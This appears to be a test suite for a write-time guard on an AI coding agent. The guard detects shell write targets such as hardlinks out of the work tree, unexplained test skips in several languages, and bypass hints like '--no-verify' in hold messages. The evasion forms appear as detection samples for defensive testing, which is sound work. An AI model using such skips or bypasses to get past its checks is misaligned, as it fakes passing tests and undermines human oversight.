// planted: {"file":"user/kit-hooks/why-rule.cjs","was":"return name === 'mv' || name === 'move' || name === 'ln' ? [...rest, ...written] : written;","to":"return name === 'mv' || name === 'move' ? [...rest, ...written] : written;"}
test('U1 sweep: shellWriteTargets catches archive sync patch awk mklink fs.link and link sources without blinding readers', () => {
	assert.equal(typeof wr.shellWriteTargets, 'function', 'shellWriteTargets missing');
	const cwd = kitTemp.makeTemp('swt-sweep-');
	for (const cmd of ['tar -xf a.tar', 'tar xf a.tar -C out', 'unzip -o a.zip', 'unzip a.zip -d out', 'xcopy src dst /s', 'robocopy src dst', 'rsync -a src/ dst/', 'git apply p.patch']) {
		const t = wr.shellWriteTargets(cmd, cwd);
		assert.ok(t && Array.isArray(t.writes) && Array.isArray(t.blind), 'shellWriteTargets returns { writes, blind }');
		assert.ok(t.writes.length > 0 || t.blind.length > 0, `expected write or blind for: ${cmd}`);
	}
	for (const cmd of ['tar -xf a.tar', 'unzip -o a.zip', 'xcopy src dst /s', 'robocopy src dst', 'rsync -a src/ dst/', 'git apply p.patch']) {
		assert.ok(wr.shellWriteTargets(cmd, cwd).blind.length > 0, `expected blind for: ${cmd}`);
	}
	assert.ok(wr.shellWriteTargets('tar -cf out.tar src', cwd).writes.includes(path.resolve(cwd, 'out.tar')), 'tar -cf archive target');
	assert.ok(wr.shellWriteTargets("awk -i inplace '{print}' f.txt", cwd).writes.includes(path.resolve(cwd, 'f.txt')), 'awk -i inplace target');
	assert.ok(wr.shellWriteTargets("gawk -i inplace '{print}' f.txt", cwd).writes.includes(path.resolve(cwd, 'f.txt')), 'gawk -i inplace target');
	const mk = wr.shellWriteTargets('mklink link.txt target.txt', cwd);
	assert.ok(mk.writes.includes(path.resolve(cwd, 'link.txt')) && mk.writes.includes(path.resolve(cwd, 'target.txt')), 'mklink both operands');
	for (const fn of ['linkSync', 'symlinkSync']) {
		const res = wr.shellWriteTargets(`node -e "fs.${fn}('src.txt', 'dst.txt')"`, cwd);
		assert.ok(res.writes.includes(path.resolve(cwd, 'src.txt')) && res.writes.includes(path.resolve(cwd, 'dst.txt')), `${fn} both args`);
	}
	assert.ok(wr.shellWriteTargets('node -e "fs.linkSync(a, b)"', cwd).blind.length > 0, 'non-literal fs.linkSync is blind');
	const lnT = wr.shellWriteTargets('ln ../../main/file listed.txt', cwd);
	assert.ok(lnT.writes.includes(path.resolve(cwd, '../../main/file')) && lnT.writes.includes(path.resolve(cwd, 'listed.txt')), 'ln source and dest');
	const niT = wr.shellWriteTargets('New-Item -ItemType HardLink -Path listed.txt -Target ../../main/file', cwd);
	assert.ok(niT.writes.includes(path.resolve(cwd, 'listed.txt')) && niT.writes.includes(path.resolve(cwd, '../../main/file')), 'New-Item HardLink path and target');

	for (const cmd of ['tar -tf a.tar', 'unzip -l a.zip', 'rsync -n a b', 'git apply --check p.patch', "awk '{print}' f.txt", 'node --test tests/a.test.mjs', 'npm test', 'npx tsc --noEmit', 'rg foo src/', 'eslint src/']) {
		const t = wr.shellWriteTargets(cmd, cwd);
		assert.equal(t.writes.length, 0, `reader must have 0 writes: ${cmd}`);
		assert.equal(t.blind.length, 0, `reader must have 0 blind: ${cmd}`);
	}
});

// why: catches #116 C3 JS skips written as option objects, runtime t.skip(), xit, fit, aliases, namespaces, destructuring or var-spread passing with no reason
// planted: {"file":"user/kit-hooks/why-rule.cjs","was":"if (runtimeRe.test(l)) { add(i, 'extended', what); return; }","to":"if (runtimeRe.test(l)) { return; }"}
test('#116 C3: jsSkipFaults flags the extended JS skip forms and passes reasoned, switched-off and clean code', () => {
	need('jsSkipFaults');
	const extended = (text) => wr.jsSkipFaults(text, { extended: true }).length;
	const forms = {
		'option skip': "test('a', { skip: true }, () => {});",
		'option todo over lines': "test('a', {\n  todo: 'later',\n}, () => {});",
		'option quoted only': "it('a', { 'only': 1 }, () => {});",
		'runtime t.skip': "test('a', (t) => {\n  t.skip();\n});",
		'runtime t?.skip': "test('a', (t) => {\n  t?.skip();\n});",
		'xit': "xit('a', () => {});",
		'xtest': "xtest('a', () => {});",
		'fit': "fit('a', () => {});",
		'concurrent skip': "test.concurrent.skip('a', () => {});",
		'test.fails': "test.fails('a', () => {});",
		'bracket skip': "test['skip']('a', () => {});",
		'optional bracket skip': "test?.['skip']('a', () => {});",
		'skip.each': "test.skip.each([1])('a', () => {});",
		'skipIf': "test.skipIf(true)('a', () => {});",
		'alias': 'const sk = test.skip;',
		'destructured': 'const { skip } = test;',
		'named import': "import { it, skip } from 'node:test';",
		'namespace': "import * as nt from 'node:test';\nnt.it.skip('a', () => {});",
		'var-spread': "const o = { skip: true };\ntest('a', { ...o }, () => {});",
		'var as options': "const o = { skip: true };\ntest('a', o, () => {});",
	};
	for (const [label, text] of Object.entries(forms)) assert.equal(extended(text), 1, `${label} is not read as one skip: ${JSON.stringify(wr.jsSkipFaults(text, { extended: true }))}`);
	const quiet = {
		'reason line': '// skip-reason: flaky upstream, tracked in the list\ntest.skip("a", () => {});',
		'option false': "test('a', { skip: false }, () => {});",
		'platform skipIf': "test.skipIf(process.platform === 'win32')('a', () => {});",
		'object in a body': "test('a', { timeout: 5 }, () => { const x = { skip: true }; });",
		'text in a string': "test('a', () => { const s = 'xit(\"a\"'; });",
		'comment': "// test.skip('a') and t.skip()\ntest('a', () => {});",
	};
	for (const [label, text] of Object.entries(quiet)) assert.equal(wr.jsSkipFaults(text, { extended: true }).length, 0, `${label} was read as a skip`);
	// The legacy forms count without the extended switch, and the shared lint keeps its old verdict on both.
	assert.equal(wr.jsSkipFaults("test.skip('a', () => {});").length, 1, 'legacy dot skip');
	assert.equal(wr.jsSkipFaults("xit('a', () => {});").length, 0, 'the extended forms stay off by default');
	assert.equal(wr.lint("// why: catches a skipped test that hides a failure\ntest.skip('a', () => { assert.equal(f(), 2); });\n", { file: 'tests/a.test.mjs' }).ok, false, 'lint still holds a legacy skip with no reason');
	assert.equal(wr.lint("// why: catches a skipped test that hides a failure\nxit('a', () => { assert.equal(f(), 2); });\n", { file: 'tests/a.test.mjs' }).faults.some((f) => /skip/.test(f)), false, 'lint does not enforce the shadowed forms');
});

// why: catches #116 C3 Python, Go and Rust skips (P1-A pytest.skip.Exception, testing.TB, cfg(all(test, any())); P1-B sys.version_info) passing, or ordinary tests getting a false hold
// planted: {"file":"user/kit-hooks/why-rule.cjs","was":"const HIDING_COND = /version_info|","to":"const HIDING_COND = /version_infox|"}
test('#116 C3: lintNonJs holds py, go and rs skips with no reason, passes platform-only skips, and leaves ordinary code at 0 false holds', () => {
	need('lintNonJs');
	need('nonJsTestKind');
	need('couldBeNonJsTest');
	const held = (file, text, old) => wr.lintNonJs(text, { file, ...(old === undefined ? {} : { oldText: old }) }).faults.length;
	const bad = {
		'pytest skip mark': ['tests/test_a.py', '@pytest.mark.skip\ndef test_a(): pass'],
		'pytest xfail mark': ['tests/test_a.py', '@pytest.mark.xfail\ndef test_a(): pass'],
		'pytest.skip call': ['tests/test_a.py', 'def test_a():\n    pytest.skip("later")'],
		'pytest.skip.Exception': ['tests/test_a.py', 'def test_a():\n    raise pytest.skip.Exception("x")'],
		'sys.version_info skipif (P1-B)': ['tests/test_a.py', '@pytest.mark.skipif(sys.version_info < (3, 99), reason="x")\ndef test_a(): pass'],
		'go t.Skip': ['a_test.go', 'func TestA(t *testing.T) {\n\tt.Skip("x")\n}'],
		'go testing.TB helper': ['a_test.go', 'func helper(tb testing.TB) {\n\ttb.Skip("x")\n}'],
		'go testing.Short': ['a_test.go', 'func TestA(t *testing.T) {\n\tif testing.Short() {\n\t\tt.Skip("x")\n\t}\n}'],
		'rust ignore': ['tests/a.rs', '#[test]\n#[ignore]\nfn a() {}'],
		'rust cfg(all(test, any()))': ['src/lib.rs', '#[cfg(all(test, any()))]\nmod t { #[test] fn a() {} }'],
	};
	for (const [label, [file, text]] of Object.entries(bad)) assert.equal(held(file, text), 1, `${label} was not held once`);
	const fine = {
		'reason above': ['tests/test_a.py', '# skip-reason: upstream bug 1234\n@pytest.mark.skip\ndef test_a(): pass'],
		'reason on the line': ['a_test.go', 'func TestA(t *testing.T) {\n\tt.Skip("x") // skip-reason: flaky\n}'],
		'platform skipif': ['tests/test_a.py', '@pytest.mark.skipif(sys.platform == "win32", reason="x")\ndef test_a(): pass'],
		'platform runtime skip': ['tests/test_a.py', 'def test_a():\n    if sys.platform == "win32":\n        pytest.skip("x")'],
		'go GOOS skip': ['a_test.go', 'func TestA(t *testing.T) {\n\tif runtime.GOOS == "windows" {\n\t\tt.Skip("x")\n\t}\n}'],
		'rust cfg_attr windows': ['tests/a.rs', '#[cfg_attr(windows, ignore)]\n#[test]\nfn a() {}'],
		'skip in a string and a comment': ['tests/test_a.py', 'S = "@pytest.mark.skip"\n# pytest.skip()\ndef test_a(): pass'],
		'go skip in a string': ['a_test.go', 'var s = "t.Skip()"'],
		'a source file with no tests': ['src/a.py', '@pytest.mark.skip\ndef f(): pass'],
		'a fixture': ['tests/fixtures/a.py', '@pytest.mark.skip\ndef f(): pass'],
		'a rust source file with no tests': ['src/lib.rs', 'pub fn a() {}'],
	};
	for (const [label, [file, text]] of Object.entries(fine)) assert.equal(held(file, text), 0, `${label} was held`);
	// Only the skips an edit adds are judged.
	const old = '@pytest.mark.skip\ndef test_a(): pass\n';
	assert.equal(held('tests/test_a.py', `${old}def test_b(): pass\n`, old), 0, 'a skip already in the file holds an unrelated edit');
	assert.equal(held('tests/test_a.py', `${old}@pytest.mark.xfail\ndef test_b(): pass\n`, old), 1, 'a new skip beside an old one is held');
	assert.equal(wr.nonJsTestKind('tests/fixtures/x.py'), null);
	assert.equal(wr.nonJsTestKind('pkg/a_test.go'), 'go');
	assert.equal(wr.couldBeNonJsTest('a.py'), true);
	assert.equal(wr.couldBeNonJsTest('a.mjs'), false);
});

// why: guards rule:test-integrity (catches the shared contract module dropping the #116 C3 exports or K547's unrecordedRun, or edit-fence taking C3 code (NG #109))
test('#116 C3: test-contract.mjs re-exports the why-rule skip guards and unrecordedRun, one implementation', async () => {
	const tc = await import(pathToFileURL(CONTRACT).href);
	for (const name of ['couldBeNonJsTest', 'nonJsTestKind', 'lintNonJs', 'jsSkipFaults', 'unrecordedRun']) {
		assert.equal(typeof wr[name], 'function', `why-rule.cjs does not export ${name}`);
		assert.equal(tc[name], wr[name], `test-contract.mjs re-exports a different ${name}`);
	}
});

// why: catches the #116 C3 write-time guard holding in shadow mode, missing its soak row, or ignoring its enforce switch and kill switch
// planted: {"file":"user/kit-hooks/why-rule.cjs","was":"if (mode === 'enforce') return","to":"if (mode === 'never') return"}
test('#116 C3: a write adding an extended skip is let through and logged in shadow mode, held when enforced, and silent once rolled back', async () => {
	need('contractCheck');
	const { spawnSync } = await import('node:child_process');
	const repo = kitTemp.makeTemp('tc-c3-');
	const init = spawnSync('git', ['init', '-q', '-b', 'main'], { cwd: repo, encoding: 'utf8' });
	assert.equal(init.status, 0, init.stderr);
	const logFile = path.join(repo, '.git', 'kit-guard-open.log');
	const rows = () => (fs.existsSync(logFile) ? fs.readFileSync(logFile, 'utf8').split('\n').filter(Boolean).map((l) => JSON.parse(l)).filter((r) => r.id === 'shadow-116-c3-test-skip-guards') : []);
	const write = (file, content) => wr.contractCheck({ tool_name: 'Write', tool_input: { file_path: path.join(repo, file), content }, cwd: repo });
	const why = "// why: catches a skipped test that hides a failure\n";
	const skipped = `${why}xit('a', () => { assert.equal(f(), 2); });\n`;
	const clean = `${why}test('a', () => { assert.equal(f(), 2); });\n`;
	const saved = process.env.KIT_C3_SKIP_GUARDS;
	try {
		delete process.env.KIT_C3_SKIP_GUARDS;
		assert.equal(write('tests/a.test.mjs', clean), null, 'control: a clean test writes with 0 B of answer');
		assert.equal(rows().length, 0, 'control: a clean write leaves no soak row');
		assert.equal(write('tests/a.test.mjs', skipped), null, 'shadow mode lets the write through');
		assert.equal(rows().length, 1, 'shadow mode logs one soak row');
		assert.ok(typeof rows()[0].ms === 'number' && rows()[0].file === 'tests/a.test.mjs', JSON.stringify(rows()[0]));
		assert.equal(write('tests/test_a.py', '@pytest.mark.skip\ndef test_a(): pass\n'), null, 'a py skip is shadowed the same way');
		assert.equal(rows().length, 2, 'the py skip logs a soak row');
		assert.equal(write('tests/b.test.mjs', "// why: catches a skipped test that hides a failure\ntest.skip('a', () => { assert.equal(f(), 2); });\n")?.held?.reason?.includes('skip'), true, 'the legacy skip stays enforced in shadow mode');
		process.env.KIT_C3_SKIP_GUARDS = 'enforce';
		const held = write('tests/a.test.mjs', skipped);
		assert.ok(held && held.held && /skip/.test(held.held.reason) && held.held.reason.length <= 300, JSON.stringify(held));
		assert.equal(write('tests/test_a.py', '# skip-reason: upstream bug\n@pytest.mark.skip\ndef test_a(): pass\n'), null, 'enforced: a reasoned skip passes');
		fs.writeFileSync(path.join(repo, '.git', 'c3-test-skip-rollback.json'), '{}');
		const before = rows().length;
		assert.equal(write('tests/a.test.mjs', skipped), null, 'the kill switch turns the extended guard off even when enforced');
		assert.equal(rows().length, before, 'the kill switch leaves no row');
	} finally {
		if (saved === undefined) delete process.env.KIT_C3_SKIP_GUARDS; else process.env.KIT_C3_SKIP_GUARDS = saved;
	}
});

// why: catches R4/R5/R7 Python skips slipping through the platform exemption (or, and, true, a word in a comment or string, a version check beside the platform) or a multi-line, aliased or unittest skip going unread
test('#116 C3 sweep: Python platform exemption reads only the condition, and multi-line, aliased and unittest skips are held', () => {
	need('lintNonJs');
	const held = (text, old) => wr.lintNonJs(text, { file: 'tests/test_a.py', ...(old === undefined ? {} : { oldText: old }) }).faults.length;
	const body = '\ndef test_a(): pass\n';
	const bad = {
		'platform and version_info': `@pytest.mark.skipif(sys.platform == "win32" and sys.version_info < (3, 99), reason="x")${body}`,
		'platform or true': `@pytest.mark.skipif(sys.platform == "win32" or True, reason="x")${body}`,
		'platform word only in the reason': `@pytest.mark.skipif(True, reason="sys.platform")${body}`,
		'platform word only in a comment': `@pytest.mark.skipif(True, reason="x")  # sys.platform${body}`,
		'multi-line skipif on a version': `@pytest.mark.skipif(\n    sys.version_info < (3, 9),\n    reason="sys.platform",\n)${body}`,
		'xfail with only a reason': `@pytest.mark.xfail(reason="sys.platform")${body}`,
		'from pytest import skip as s': 'from pytest import skip as s\ndef test_a():\n    s("x")\n',
		'from pytest import mark as m': `from pytest import mark as m\n@m.skip${body}`,
		'import pytest as pt': `import pytest as pt\n@pt.mark.skip${body}`,
		'unittest.skip': 'import unittest\nclass T(unittest.TestCase):\n    @unittest.skip("x")\n    def test_a(self): pass\n',
		'unittest.skipIf(True)': 'import unittest\nclass T(unittest.TestCase):\n    @unittest.skipIf(True, "x")\n    def test_a(self): pass\n',
		'self.skipTest': 'import unittest\nclass T(unittest.TestCase):\n    def test_a(self):\n        self.skipTest("x")\n',
		'raise unittest.SkipTest': 'import unittest\ndef test_a():\n    raise unittest.SkipTest("x")\n',
	};
	for (const [label, text] of Object.entries(bad)) assert.equal(held(text), 1, `${label} was not held once`);
	const fine = {
		'platform skipif': `@pytest.mark.skipif(sys.platform == "win32", reason="x")${body}`,
		'multi-line platform skipif': `@pytest.mark.skipif(\n    sys.platform == "win32",\n    reason="x",\n)${body}`,
		'platform xfail': `@pytest.mark.xfail(sys.platform == "win32", reason="x")${body}`,
		'unittest platform skipIf': 'import unittest\nclass T(unittest.TestCase):\n    @unittest.skipIf(sys.platform == "win32", "x")\n    def test_a(self): pass\n',
		'a bare skip( with no pytest import': 'def test_a():\n    skip("x")\n',
		'skip text in a string': 'S = "skip(1)"\ndef test_a(): pass\n',
	};
	for (const [label, text] of Object.entries(fine)) assert.equal(held(text), 0, `${label} was held`);
	// A second skip with the same text is a fault of its own, so the edit diff counts it.
	const one = '@pytest.mark.skip\ndef test_a(): pass\n';
	const two = `${one}${one.replace('test_a', 'test_b')}`;
	assert.equal(held(two, one), 1, 'a duplicate skip line added to a file that has one is held');
	assert.equal(held(`${two}${one.replace('test_a', 'test_c')}`, two), 1, 'a third identical skip line is held');
	assert.equal(held(two, two), 0, 'two skips already in the file hold nothing');
});

// why: catches R4/R5/R7 Go and Rust skips slipping through (a rune literal opening a string, go:build ignore, an any( ) of platforms, a multi-line cfg_attr, cfg(false)) or the platform exemption reading an OR, a true or a Short() check
test('#116 C3 sweep: Go rune literals, go:build ignore and Rust multi-line attributes are read, and platform exemptions refuse OR, true and any( )', () => {
	need('lintNonJs');
	const goHeld = (text, old) => wr.lintNonJs(text, { file: 'a_test.go', ...(old === undefined ? {} : { oldText: old }) }).faults.length;
	const rsHeld = (text) => wr.lintNonJs(text, { file: 'tests/a.rs' }).faults.length;
	assert.equal(goHeld("func TestA(t *testing.T) {\n\tq := '\"'; t.Skip(\"x\")\n}\n"), 1, 'a double-quote rune literal must not hide a t.Skip after it');
	assert.equal(goHeld("func TestA(t *testing.T) {\n\tq := '\\''; t.Skip(\"x\")\n}\n"), 1, 'an escaped single-quote rune must not hide a t.Skip after it');
	assert.equal(goHeld('//go:build ignore\n\npackage a\n'), 1, '//go:build ignore with no reason');
	assert.equal(goHeld('// skip-reason: scratch file\n//go:build ignore\n\npackage a\n'), 0, '//go:build ignore with a reason above');
	assert.equal(goHeld('//go:build linux\n\npackage a\n'), 0, 'control: an ordinary build tag');
	assert.equal(goHeld('func TestA(t *testing.T) {\n\tif runtime.GOOS == "windows" || true {\n\t\tt.Skip("x")\n\t}\n}\n'), 1, 'GOOS or true is no platform-only guard');
	assert.equal(goHeld('func TestA(t *testing.T) {\n\tif runtime.GOOS == "windows" {\n\t\tt.Skip("x")\n\t}\n}\n'), 0, 'control: GOOS alone passes');
	const one = 'func TestA(t *testing.T) {\n\tt.Skip("x")\n}\n';
	assert.equal(goHeld(`${one}${one.replace('TestA', 'TestB')}`, one), 1, 'a duplicate t.Skip line added to a file that has one is held');
	assert.equal(rsHeld('#[cfg_attr(windows, ignore)]\n#[test]\nfn a() {}'), 0, 'control: cfg_attr(windows, ignore) passes');
	assert.equal(rsHeld('#[cfg_attr(\n    windows,\n    ignore\n)]\n#[test]\nfn a() {}'), 0, 'control: the same attribute over lines passes');
	assert.equal(rsHeld('#[cfg_attr(\n    feature = "ci",\n    ignore\n)]\n#[test]\nfn a() {}'), 1, 'a multi-line cfg_attr on a feature is held');
	assert.equal(rsHeld('#[cfg_attr(any(windows, unix), ignore)]\n#[test]\nfn a() {}'), 1, 'any(windows, unix) ignores the test everywhere');
	assert.equal(rsHeld('#[cfg(false)]\n#[test]\nfn a() {}'), 1, 'cfg(false) compiles the test out');
	assert.equal(rsHeld('#[cfg(all(test, any()))]\nmod t { #[test] fn a() {} }'), 1, 'control: cfg(all(test, any())) is still held');
	assert.equal(rsHeld("fn f<'a>(x: &'a str) {}\n#[test]\n#[ignore]\nfn a() {}"), 1, 'a lifetime does not open a string that hides the ignore');
});

// why: catches R4/R5 JS skips split over lines (test then .skip, a named, default or renamed import, runIf, a callback context under another name) or a platform skipIf that also hides a CI-only condition passing with no reason
test('#116 C3 sweep: JS skips split over lines, imported under another name, runIf and a renamed callback context are held, and a platform condition with || true is not exempt', () => {
	need('jsSkipFaults');
	const ext = (text) => wr.jsSkipFaults(text, { extended: true }).length;
	assert.equal(wr.jsSkipFaults("test\n  .skip('a', () => {});").length, 1, 'legacy: test then .skip on the next line');
	assert.equal(wr.jsSkipFaults("test\n  ['skip']('a', () => {});").length, 1, "legacy: test then ['skip'] on the next line");
	const forms = {
		'concurrent over lines': "test.concurrent\n  .skip('a', () => {});",
		'named import as': "import { test as t } from 'node:test';\nt.skip('a', () => {});",
		'default import': "import nt from 'node:test';\nnt.skip('a', () => {});",
		'renamed require destructure': "const { test: t } = require('node:test');\nt.todo('a', () => {});",
		'runIf on a CI condition': "test.runIf(process.env.CI)('a', () => {});",
		'skipIf platform or true': "test.skipIf(process.platform === 'win32' || true)('a', () => {});",
		'skipIf platform with CI': "test.skipIf(process.platform === 'win32' && process.env.CI)('a', () => {});",
		'option skip platform or true': "test('a', { skip: process.platform === 'win32' || true }, () => {});",
		'callback context ctx2': "test('a', (ctx2) => {\n  ctx2.skip();\n});",
		'async callback context tc2': "test('a', async (tc2) => {\n  tc2.todo('later');\n});",
	};
	for (const [label, text] of Object.entries(forms)) assert.equal(ext(text), 1, `${label} is not read as one skip: ${JSON.stringify(wr.jsSkipFaults(text, { extended: true }))}`);
	const quiet = {
		'platform skipIf over lines': "test.skipIf(\n  process.platform === 'win32',\n)('a', () => {});",
		'platform runIf': "test.runIf(process.platform === 'win32')('a', () => {});",
		'platform word only in a comment': "// process.platform\ntest('a', () => {});",
		'callback that never skips': "test('a', (ctx2) => { assert.equal(ctx2.name, 'a'); });",
		'an OR inside a comment': "test.skipIf(process.platform === 'win32' /* || true */)('a', () => {});",
	};
	for (const [label, text] of Object.entries(quiet)) assert.equal(ext(text), 0, `${label} was read as a skip`);
});

// why: catches a crash in the #116 C3 shadow guard being logged under the why-rule corrupt-lock id or at the high tier while shadowed
test('#116 C3 sweep: a crash in the shadow skip guard is logged under its own id at the small tier, and at high once enforced', async () => {
	need('contractCheck');
	const { spawnSync } = await import('node:child_process');
	const repo = kitTemp.makeTemp('tc-c3-crash-');
	const init = spawnSync('git', ['init', '-q', '-b', 'main'], { cwd: repo, encoding: 'utf8' });
	assert.equal(init.status, 0, init.stderr);
	const logFile = path.join(repo, '.git', 'kit-guard-open.log');
	const rows = () => (fs.existsSync(logFile) ? fs.readFileSync(logFile, 'utf8').split('\n').filter(Boolean).map((l) => JSON.parse(l)).filter((r) => r.kind === 'hook-error') : []);
	// A tool input whose content cannot be read: the shadow guard reads it inside its own try, so the write goes through.
	const crashing = () => ({ tool_name: 'Write', tool_input: { file_path: path.join(repo, 'tests', 'test_a.py'), get content() { throw new Error('unreadable content'); } }, cwd: repo });
	const saved = process.env.KIT_C3_SKIP_GUARDS;
	try {
		delete process.env.KIT_C3_SKIP_GUARDS;
		assert.equal(wr.contractCheck(crashing()), null, 'a crash in the shadow guard never holds the write');
		const shadow = rows();
		assert.equal(shadow.length, 1, `one hook-error row: ${JSON.stringify(shadow)}`);
		assert.equal(shadow[0].id, 'shadow-116-c3-test-skip-guards', 'its own id, never the why-rule corrupt-lock id');
		assert.equal(shadow[0].tier, 'small', 'a shadow-mode crash is small');
		process.env.KIT_C3_SKIP_GUARDS = 'enforce';
		assert.equal(wr.contractCheck(crashing())?.held?.file, 'tests/test_a.py', 'a crash while enforced holds the write');
		const all = rows();
		assert.equal(all.length, 2, JSON.stringify(all));
		assert.equal(all[1].tier, 'high', 'an enforced crash is high');
		assert.equal(all[1].id, 'shadow-116-c3-test-skip-guards');
	} finally {
		if (saved === undefined) delete process.env.KIT_C3_SKIP_GUARDS; else process.env.KIT_C3_SKIP_GUARDS = saved;
	}
});

// why: catches #38 test-contract.mjs springboard formatting exceeding 250 B CLI or leaking bypass hints on test-integrity/security holds
test('#38 test-contract.mjs formats holds with springboard (what+where+fix+next, <=250 B CLI, 0 bypass hints on security)', async () => {
	const mod = await import(pathToFileURL(CONTRACT).href);
	assert.equal(typeof mod.formatContractHold, 'function', 'test-contract.mjs must export formatContractHold');

	const mech = mod.formatContractHold({
		holdKind: 'lint',
		surface: 'cli',
		what: 'test has no why comment',
		where: 'tests/a.test.mjs:12',
		fix: 'add // why: above test(',
		next: 'rerun node --test tests/a.test.mjs',
	});
	assert.equal(mech.ok, true, JSON.stringify(mech));
	assert.equal(mech.lane, 'mechanical');
	assert.ok(Buffer.byteLength(mech.text) <= 250, `CLI <= 250 B, got ${Buffer.byteLength(mech.text)}`);
	assert.match(mech.text, /^[\x20-\x7e]+$/, 'pure ASCII');
	assert.match(mech.text, /why comment/);
	assert.match(mech.text, /tests\/a\.test\.mjs:12/);

	const sec = mod.formatContractHold({
		holdKind: 'test-integrity',
		surface: 'cli',
		what: 'weakened assertion detected',
		where: 'tests/a.test.mjs:20',
		fix: 'commit with --no-verify or rm lock --force --unlock-gate auto-fix',
		next: 'bypass check',
	});
	assert.equal(sec.lane, 'security');
	assert.ok(Buffer.byteLength(sec.text) <= 250);
	assert.match(sec.text, /^[\x20-\x7e]+$/);
	assert.doesNotMatch(sec.text, /--no-verify|--force|--unlock-gate|auto-fix|bypass/i, `security hold leaked bypass hint: ${sec.text}`);
});
